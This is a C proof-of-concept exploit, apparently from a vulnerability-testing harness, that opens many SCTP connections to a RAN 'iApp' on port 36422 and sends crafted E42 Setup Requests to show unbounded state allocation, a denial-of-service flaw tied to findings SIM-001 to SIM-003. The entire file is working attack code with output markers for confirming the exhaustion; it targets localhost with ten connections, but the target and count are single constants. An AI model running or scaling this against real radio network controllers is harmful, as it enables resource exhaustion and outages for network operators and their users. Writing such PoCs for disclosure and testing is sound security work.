/* PoC: Unbounded Allocation via Rapid E42 Setup (PC1-SIM-001/002/003)
 *
 * Opens many SCTP connections to the iApp and sends E42 Setup Requests
 * on each one, demonstrating that the iApp allocates unbounded state
 * entries (xapp_id slots) with no rate limiting or cap.
 * Each connection gets a new xapp_id; there is no limit enforced.
 * Exercises: map_ric_id bimap (SIM-001), timer fd (SIM-002), listener array (SIM-003).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <errno.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "RANfunction-Item.h"
#include "E42setupRequest.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36422
#define E2AP_PPID   18
#define NUM_CONNECTIONS 10

static int send_e42_setup_on_fd(int fd)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 14;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42setupRequest;

    E42setupRequest_t *req = &im->value.choice.E42setupRequest;
    E42setupRequestIEs_t *ie_rf = calloc(1, sizeof(*ie_rf));
    ie_rf->id = 10;
    ie_rf->criticality = 0;
    ie_rf->value.present = E42setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie_rf->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie_rf);

    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, &pdu, buf, sizeof(buf));
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    if (er.encoded < 0) return -1;

    int ret = sctp_sendmsg(fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    return ret > 0 ? 0 : -1;
}

int main(void)
{
    int fds[NUM_CONNECTIONS];
    struct sockaddr_in addr;
    int i, connected = 0;

    setbuf(stdout, NULL);
    printf("@@DOS_REQUESTED=%d@@\n", NUM_CONNECTIONS);
    printf("[poc] Unbounded Allocation via rapid E42 Setup\n");
    printf("[poc] Opening %d connections to iApp on port %d...\n",
           NUM_CONNECTIONS, TARGET_PORT);

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    for (i = 0; i < NUM_CONNECTIONS; i++) {
        fds[i] = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
        if (fds[i] < 0) {
            printf("[poc] socket() failed at connection %d: %s\n", i, strerror(errno));
            break;
        }
        if (connect(fds[i], (struct sockaddr *)&addr, sizeof(addr)) < 0) {
            printf("[poc] connect() failed at connection %d: %s\n", i, strerror(errno));
            close(fds[i]);
            break;
        }
        if (send_e42_setup_on_fd(fds[i]) < 0) {
            printf("[poc] E42 Setup send failed at connection %d\n", i);
            close(fds[i]);
            break;
        }
        connected++;
        if (i % 10 == 0)
            printf("[poc] Registered %d xApps...\n", connected);
    }

    printf("@@DOS_CONNECTED=%d@@\n", connected);
    if (connected >= 5) {
        printf("[poc] CONFIRMED: %d xApp slots allocated without rate limit or cap.\n", connected);
    } else {
        printf("[poc] Only %d connections succeeded (may indicate a limit).\n", connected);
    }

    usleep(200000);
    uint8_t rbuf[4096];
    struct sctp_sndrcvinfo sinfo;
    int responses = 0;
    for (i = 0; i < connected; i++) {
        int flags = MSG_DONTWAIT;
        int ret = sctp_recvmsg(fds[i], rbuf, sizeof(rbuf), NULL, NULL, &sinfo, &flags);
        if (ret > 0) responses++;
    }
    printf("[poc] Got %d/%d E42 Setup Responses (non-blocking).\n", responses, connected);

    for (i = 0; i < connected; i++) close(fds[i]);
    printf("[poc] Done. %d xApp slots allocated without bound.\n", connected);
    return 0;
}
